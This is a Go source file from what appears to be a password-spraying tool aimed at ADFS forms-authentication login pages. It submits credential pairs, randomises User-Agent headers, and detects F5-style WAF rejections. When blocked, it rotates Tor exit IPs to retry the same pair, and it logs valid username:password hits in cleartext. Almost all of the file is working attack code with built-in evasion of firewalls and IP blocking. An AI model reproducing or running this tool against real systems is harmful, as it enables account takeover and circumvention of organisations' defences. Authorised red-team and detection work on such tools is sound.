package main

import (
	"net/url"
	"strings"
)

// adfs.go tests credentials against an ADFS forms-authentication endpoint and
// interprets the result, including WAF-rejection handling.

// maxWAFRetries bounds how many times a single pair is retried through a fresh
// Tor circuit after a WAF rejection.
const maxWAFRetries = 2

// originHeader derives the Origin header (scheme://host) from the ADFS URL.
//
// Note: the original tool tried to do this with a string split on the literal
// "dafs"/"adfs" and had a typo that left Origin equal to the full URL. Parsing
// the URL and taking scheme+host is both correct and simpler.
func originHeader(authURL string) string {
	u, err := url.Parse(authURL)
	if err != nil || u.Host == "" {
		return authURL
	}
	return u.Scheme + "://" + u.Host
}

// checkADFS POSTs one credential to the ADFS login form and classifies the
// outcome. It returns true only for genuinely valid credentials.
//
// wafRetries tracks Tor-circuit retries after WAF rejections and must start at 0.
func (s *Sprayer) checkADFS(cred Credential, counter, total, wafRetries int) bool {
	headers := map[string]string{
		"User-Agent":      randomUserAgent(),
		"Accept":          "application/json, text/javascript, */*; q=0.01",
		"Accept-Language": "es-ES,es;q=0.8,en-US;q=0.5,en;q=0.3",
		"Content-Type":    "application/x-www-form-urlencoded",
		"Origin":          originHeader(s.authURL),
		"Referer":         s.authURL,
		"Connection":      "close",
	}
	form := url.Values{
		"UserName":   {cred.User},
		"Password":   {cred.Password},
		"AuthMethod": {"FormsAuthentication"},
	}
	body := form.Encode()

	resp, err := doRequest("POST", s.authURL, headers, body, s.currentProxy, newCookieJar())
	debugRequest(s.cfg, "ADFS POST", "POST", s.authURL, headers, body, resp, err, s.currentProxy)
	if err != nil {
		// The original retried forever on errors, risking an infinite loop.
		// We log once and move on; the pair is simply left untested.
		printError("[%d/%d] %s - Request error (pair left untested): %v", counter, total, now(), err)
		return false
	}

	// --- WAF-aware decision matrix ---
	// A WAF rejection (e.g. F5 BIG-IP ASM: 302 -> /deny then 403) means the
	// SOURCE IP was blocked; ADFS never judged the credentials. This is
	// INDETERMINATE and must never be logged as CORRECT (false positive).
	if isWAFBlocked(resp) {
		writeTested(s.cfg.LogFile, cred, "WAF_BLOCKED", s.currentIP)
		printWarn("[%d/%d] %s - WAF REJECTED the request (final HTTP %d, source IP: %s) - result INDETERMINATE",
			counter, total, now(), resp.statusCode, ipLabel(s.currentIP))

		// If Tor is available, rotate to a new exit IP and retry the same pair.
		if s.tor != nil && wafRetries < maxWAFRetries {
			if newIP, rerr := s.tor.RotateIP(); rerr != nil {
				printError("Could not rotate Tor IP: %v", rerr)
			} else if newIP != "" && newIP != s.currentIP {
				s.currentIP = newIP
				printTor("Rotated Tor IP to %s - retrying same pair", newIP)
				return s.checkADFS(cred, counter, total, wafRetries+1)
			}
		}
		printWarn("Pair logged as WAF_BLOCKED - retest it later (it is NOT a failed credential)")
		return false
	}

	switch {
	// Genuine success: the POST was redirected (to the STS) AND ended on 200.
	case len(resp.redirects) > 0 && resp.statusCode == 200:
		writeTested(s.cfg.LogFile, cred, "CORRECT", s.currentIP)
		printSuccess("[%d/%d] %s - CORRECT credentials found: %s:%s", counter, total, now(), cred.User, cred.Password)
		return true

	// Login page re-displayed (200, no redirect): authentication failed.
	case len(resp.redirects) == 0 && resp.statusCode == 200:
		writeTested(s.cfg.LogFile, cred, "FAILED", s.currentIP)
		printFailure("[%d/%d] %s - Incorrect credentials: %s:%s", counter, total, now(), cred.User, cred.Password)
		return false

	// Anything else is unexpected: record it, do not guess.
	default:
		printWarn("[%d/%d] %s - Unexpected response (HTTP %d, redirects: %d) - logged as UNKNOWN",
			counter, total, now(), resp.statusCode, len(resp.redirects))
		writeTested(s.cfg.LogFile, cred, "UNKNOWN", s.currentIP)
		return false
	}
}

// isWAFBlocked reports whether the response looks like a WAF rejection rather
// than an ADFS auth verdict: a 403, or a redirect through a "/deny" path.
func isWAFBlocked(resp *httpResponse) bool {
	if resp.statusCode == 403 {
		return true
	}
	for _, u := range resp.redirects {
		if strings.Contains(strings.ToLower(u.Path), "/deny") {
			return true
		}
	}
	return false
}

// ipLabel renders an IP for display, substituting "direct" when none is known.
func ipLabel(ip string) string {
	if ip == "" {
		return "direct"
	}
	return ip
}
